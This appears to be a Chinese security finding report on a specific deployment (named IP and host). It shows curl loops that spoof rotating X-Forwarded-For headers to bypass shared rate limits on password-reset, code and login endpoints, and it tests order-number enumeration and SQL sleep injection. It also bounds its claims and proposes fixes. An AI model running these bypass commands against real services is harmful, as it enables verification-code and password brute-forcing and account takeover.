# 第二部署 :8090 认证限流桶键取客户端可控 X-Forwarded-For（429 防护可绕）+ 订单号不可枚举的定量收口

## 一、结论一句话

`/api/auth/password/forgot`、`/api/auth/password/code`、`/api/auth/login` 共用**一个按 IP 维度**的限流桶，而 IP 标识取自**客户端可伪造的 `X-Forwarded-For` 首值**。逐发换一个伪造 XFF 即可把 429 防护整体绕开 —— 等于同时拆掉「找回密码 6 位验证码校验」「登录口令凭据强度验证」「短信下发」三条链的闸门。

## 二、前置条件

1. 第二部署源站可达（明文 HTTP、非标端口，本例 `154.91.82.188:8090`；同后端 `:8091` 亦在）。
2. 请求必须带 `Host: <对外域名>` 对齐 vhost（该 vhost 为 catch-all，但不带 Host 可能落到默认站点）。
3. 无需任何账号或 token：找回密码与验证码下发本身就是免鉴权接口。
4. **必须 `curl --noproxy '*'` 直连**；走平台 mitm 代理会串台/改写响应，是本类验证最常见假阴性来源。
5. 对照组必须**同手机号、同 body、0 间隔交错发送**，唯一变量只能是 XFF —— 否则令牌桶自然回填足以解释差异。

## 三、核心对照（8 轮严格交错）

```bash
B='http://154.91.82.188:8090'; VH='h5.ytyhtu.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BD='{"phone":"<格式合法的测试号>","code":"000000","new_password":"NewPass123"}'
```

### A 组：不带伪造头（造 429 基线）

```bash
for i in $(seq 1 8); do
  curl -s --noproxy '*' -X POST "$B/api/auth/password/forgot" -H "Host: $VH" -A "$UA" \
       -H 'Content-Type: application/json' --data-binary "$BD" -w ' %{http_code}\n'
done
```

实测回显：

```text
A_noheader_0 429 {"error":"請求過於頻繁，請稍後再試"}
A_noheader_1 429
A_noheader_2 429
A_noheader_3 400 {"error":"驗證碼錯誤或已過期"}
A_noheader_4 429
A_noheader_5 429
A_noheader_6 429
A_noheader_7 429
→ 统计 1×400 + 7×429
```

### B 组：每轮紧随 A 组，带唯一伪造 XFF

```bash
for i in $(seq 100 107); do
  curl -s --noproxy '*' -X POST "$B/api/auth/password/forgot" -H "Host: $VH" -A "$UA" \
       -H 'Content-Type: application/json' -H "X-Forwarded-For: 100.64.7.$i" \
       --data-binary "$BD" -w ' %{http_code}\n'
done
```

实测回显：

```text
B_xff_0..7 全部 400 {"error":"驗證碼錯誤或已過期"}
→ 统计 8×400，零 429
```

两组在同一秒内交错，唯一变量是 `X-Forwarded-For` ⇒ 桶 key 取自该头。

### 单发最小复现

```bash
# 去掉 XFF → 429 | 48B
curl -s --noproxy '*' -X POST "$B/api/auth/password/forgot" -H "Host: $VH" -A "$UA" \
     -H 'Content-Type: application/json' \
     --data-binary '{"phone":"<测试号>","code":"000000","new_password":"NewPass123"}' -w ' %{http_code} %{size_download}\n'
# 加上任意 XFF → 400 | 39B
curl -s --noproxy '*' -X POST "$B/api/auth/password/forgot" -H "Host: $VH" -A "$UA" \
     -H 'Content-Type: application/json' -H 'X-Forwarded-For: 100.64.7.101' \
     --data-binary '{"phone":"<测试号>","code":"000000","new_password":"NewPass123"}' -w ' %{http_code} %{size_download}\n'
```

## 四、独立复现（排除单次抖动/令牌桶回填）

| 轮次 | 请求构造 | 结果 |
|---|---|---|
| phase1 | 无头连发 6 发 | 400,429,429,429,429,400 |
| phase2 | 紧接着**换手机号**，仍无头 | 429,429 ← 换号不解除，说明桶含 IP 维度 |
| phase3 | 同号 + `X-Forwarded-For: 10.9.9.1~6` | 6 发全 400 |
| phase4 | 同号 + `X-Forwarded-For: 172.16.5.11~16` | 6 发全 400 |
| phase5 | 30 连发唯一 `198.18.x.x` | 前 7 发全 400，无锁定、无强制验证码失效 |

## 五、跨端点同桶（绕一次 = 三条链同时解开）

一个桶打满后：

```text
POST /api/auth/password/code  → 429 | 48B {"error":"請求過於頻繁，請稍後再試"}
POST /api/auth/login          → 429 | 48B 同上
```

⇒ 限流按 **IP（非按端点）** 共享：绕过一次即同时解开找回密码验证码校验、登录口令尝试、短信下发。

**注意反例**：`/api/sms/send`（scene=forgot）表现不同 —— 不带伪造头时第 1 发 `200 | 32B 驗證碼已發送`、随后 5 发 429；**换唯一 XFF 仍 6 发全 429**，该端点未能确认可绕，如实标注，不要套用同一结论。

## 六、伪造面定量收口（同一轮的阴性结论，别重复踩）

针对同部署 `POST /api/pay/mock/{orderNo}`（零鉴权改写支付状态）追问「能否批量伪造他人订单」，全部阴性：

1. **order_no 结构已破译（12 样本）**：29 位 = `[0:19]` 19 位纳秒时间戳（UnixNano，与 created_at 吻合到微秒）+ `[19:23]` 4 位 user_id（12/12 恒为同一账号）+ `[23:29]` 6 位尾段。
2. **尾 6 位是真随机**：12 样本零重复、范围 112399–996171；4 条派生假设（ns%1e6、`(ns//1000)%1e6`、`(ns//1e9)%1e6`、`(ns>>3)%1e6`）命中 0/12；连续 6 单做同余求解 `x_{n+1}=a·x_n+c mod 1e6` **无解** ⇒ 按密码学随机处理。
3. **mock 匹配语义 = 完整 29 位精确匹配**：自增 id（`71`/`72`，含自己的单）、`999999`、19 位前缀、23 位前缀、完整单号加尾 0（30 位）**全部 500 | 28B {"error":"record not found"}** ⇒ 不收整数 id、不收前缀、不做模糊转换。
4. **查表参数化**：6 个 `SLEEP` 注入变体全 500，无延迟分叉。
5. **无按 order_no 的只读回查接口**：12 条候选路径全 404 | 18B。
6. **无限速但不可穷举**：40 发零 429，但需 10^12 组合 ≈ 1.4×10^4 年。
7. **只读 IDOR 全阴**：40 条 id 路径 404 | 18B；12 种查询参数变体返回体逐字节相同且 user_id 恒为同一值。

⇒ **「批量伪造他人订单」不成立**，实际风险完全取决于 order_no 是否经其他渠道泄露（前端 URL `/pay/{orderNo}` + 明文 HTTP + 无 `Referrer-Policy` 构成潜在通道，当前因零第三方外链未成立）。

## 七、边界（不夸大）

- **已确证**：429 防护可被单个 HTTP 头绕过，两轮独立复现（8/8 与 12/12），跨网段有效。
- **未确证**：绕过后能否真正枚举成功 —— 该部署用户表内一个已注册手机号都拿不到（bundle 里唯一 11 位字面量是 hls.js 常量，注册被 invite_code 封死，主站有效码不通用）。因此「6 位码枚举接管」只是能力推断，不是实测结果；本轮未对任何真实用户号做批量尝试。
- **定级 medium**：防护控制失效确定成立，实际危害取决于能否在该库取得一个已注册号。

## 八、证伪条件

若带唯一 `X-Forwarded-For` 的请求同样被 429（且与不带头的请求无差异），或桶 key 实为 TCP 对端地址、上述差异只是令牌桶自然回填 ⇒ 本条不成立。实测为同秒交错、8 轮重复、两组 400/429 分布完全分离；若为回填，A、B 两组应同比例出现 429，与观测不符。

## 九、修复建议

- 限流桶键一律取 **TCP 对端地址**，或只信任由本层代理显式覆盖并清洗过的头（`RemoteAddr` 优先，XFF 仅在「来源属于已知 LB 网段」时才解析，且取**可信链最右**而非最左）。
- 认证族接口（forgot / code / login / sms）除 IP 桶外，必须叠加**按账号/手机号维度**的独立计数与锁定，避免单 IP 绕过即全线失守。
- 对同一手机号的验证码下发与校验加「发送-校验」绑定与失败次数上限，避免验证码枚举。